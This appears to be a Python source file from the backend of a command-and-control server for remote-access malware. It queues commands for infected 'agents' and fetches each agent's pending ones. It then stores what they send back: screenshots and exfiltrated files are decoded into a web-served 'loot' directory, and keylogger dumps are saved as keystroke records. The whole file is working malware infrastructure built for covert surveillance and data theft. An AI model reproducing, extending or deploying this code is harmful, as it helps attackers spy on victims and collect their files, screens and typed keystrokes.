import base64
import os
import uuid
from datetime import datetime, timezone
from typing import List, Optional
from sqlalchemy.ext.asyncio import AsyncSession
from sqlalchemy import select, delete
from sqlalchemy.orm import selectinload

from app import models, schemas
from app.models import TaskStatus


async def create_command(
    db: AsyncSession, command_data: schemas.CommandCreate, user_id: str
) -> models.Command:

    stmt = select(models.Agent).where(models.Agent.id == command_data.agent_id)
    result = await db.execute(stmt)
    agent = result.scalar_one_or_none()

    if not agent:
        raise ValueError(f"Agent with ID {command_data.agent_id} not found.")

    db_command = models.Command(
        agent_id=command_data.agent_id,
        user_id=user_id,
        cmd=command_data.cmd,
        status=TaskStatus.PENDING,
        timestamp=datetime.now(timezone.utc),
    )

    db.add(db_command)
    await db.commit()
    await db.refresh(db_command)

    # Return with relationships loaded
    return await get_command_by_id(db, db_command.id)


async def get_pending_commands(db: AsyncSession, agent_id: str) -> List[models.Command]:
    stmt = (
        select(models.Command)
        .where(models.Command.agent_id == agent_id)
        .where(models.Command.status == TaskStatus.PENDING)
        .order_by(models.Command.timestamp.asc())
    )
    result = await db.execute(stmt)
    return result.scalars().all()


async def update_command_result(
    db: AsyncSession,
    command_id: str,
    output: str,
    status: TaskStatus = TaskStatus.EXECUTED,
) -> Optional[models.Command]:

    stmt = select(models.Command).where(models.Command.id == command_id).options(selectinload(models.Command.agent))
    result = await db.execute(stmt)
    db_cmd = result.scalar_one_or_none()

    if not db_cmd:
        return None


    if status == "Error":
        status = "error"  # Matches TaskStatus.ERROR
    elif status == "Completed":
        status = TaskStatus.COMPLETED # Matches "Completed"

    db_cmd.status = status
    db_cmd.output = output if output else ""

    cmd_upper = db_cmd.cmd.upper()
    print(f"[DEBUG] Processing Result: CMD={cmd_upper} STATUS={status} OUTPUT_LEN={len(output) if output else 0}")
    
    if status == TaskStatus.COMPLETED or status == "Completed": # Agent sends "Completed" string
         if cmd_upper.startswith("SCREENSHOT") and "base64," in output:
             try:
                
                 header, b64 = output.split("base64,")
                 filename = f"screenshot_{uuid.uuid4().hex}.png"
                 await _save_loot(db, db_cmd, filename, b64, "image/png")
                 
                
                 db_cmd.output = f"[Screenshot saved to Loot: {filename}]"
                 
             except Exception as e:
                 print(f"Error saving screenshot: {e}")

         elif (cmd_upper.startswith("UPLOAD") or cmd_upper.startswith("DOWNLOAD")) and ":" in output:
             try:

                 parts = output.rsplit(":", 1)
                 if len(parts) == 2:
                     fname_orig = parts[0]
                     b64 = parts[1]
                    
                     await _save_loot(db, db_cmd, fname_orig, b64, "file/upload")
                     
                    
                     db_cmd.output = f"[File saved to Loot: {fname_orig}]"
                     
             except Exception as e:
                 print(f"Error saving upload: {e}")

         elif cmd_upper.startswith("KEYLOG_DUMP"):
             try:
                 
                 if output and len(output) > 0:
                    keystroke = models.Keystroke(
                        agent_id=db_cmd.agent_id,
                        window_title="Keylog Dump", 
                        content=output,
                        timestamp=datetime.now(timezone.utc)
                    )
                    db.add(keystroke)
             
             except Exception as e:
                 print(f"Error saving keylogs: {e}")

    await db.commit()
    await db.refresh(db_cmd)
    return db_cmd

async def _save_loot(db: AsyncSession, cmd: models.Command, filename: str, b64_data: str, file_type: str):
    # Ensure directory exists
    loot_dir = "static/loot"  
    os.makedirs(loot_dir, exist_ok=True)
    
    # Store unique name on disk, keep original name in DB
    unique_name = f"{uuid.uuid4().hex}_{filename}"
    file_path = os.path.join(loot_dir, unique_name)
    
    # Decode and Write
    try:
        data = base64.b64decode(b64_data)
        with open(file_path, "wb") as f:
            f.write(data)
            
        # Create Loot Entry
        loot = models.Loot(
            agent_id=cmd.agent_id,
            command_id=cmd.id,
            filename=filename,
            local_path=f"/static/loot/{unique_name}", # Web accessible path assuming static mount
            file_type=file_type,
            timestamp=datetime.now(timezone.utc)
        )
        db.add(loot)
        
    except Exception as e:
        print(f"Failed to process loot: {e}")


async def get_agent_history(
    db: AsyncSession, agent_id: str, limit: int = 50
) -> List[models.Command]:
    stmt = (
        select(models.Command)
        .where(models.Command.agent_id == agent_id)
        .options(selectinload(models.Command.user))
        .order_by(models.Command.timestamp.desc())
        .limit(limit)
    )
    result = await db.execute(stmt)
    return result.scalars().all()


async def get_command_by_id(
    db: AsyncSession, command_id: str
) -> Optional[models.Command]:
    stmt = (
        select(models.Command)
        .where(models.Command.id == command_id)
        .options(selectinload(models.Command.agent), selectinload(models.Command.user))
    )
    result = await db.execute(stmt)
    return result.scalar_one_or_none()


async def delete_command(db: AsyncSession, command_id: str) -> bool:
    stmt = select(models.Command).where(models.Command.id == command_id)
    result = await db.execute(stmt)
    cmd = result.scalar_one_or_none()

    if not cmd:
        return False

    await db.delete(cmd)
    await db.commit()
    return True


async def get_all_commands(db: AsyncSession, limit: int = 100) -> List[models.Command]:
    stmt = (
        select(models.Command)
        .options(selectinload(models.Command.agent), selectinload(models.Command.user))
        .order_by(models.Command.timestamp.desc())
        .limit(limit)
    )
    result = await db.execute(stmt)
    return result.scalars().all()
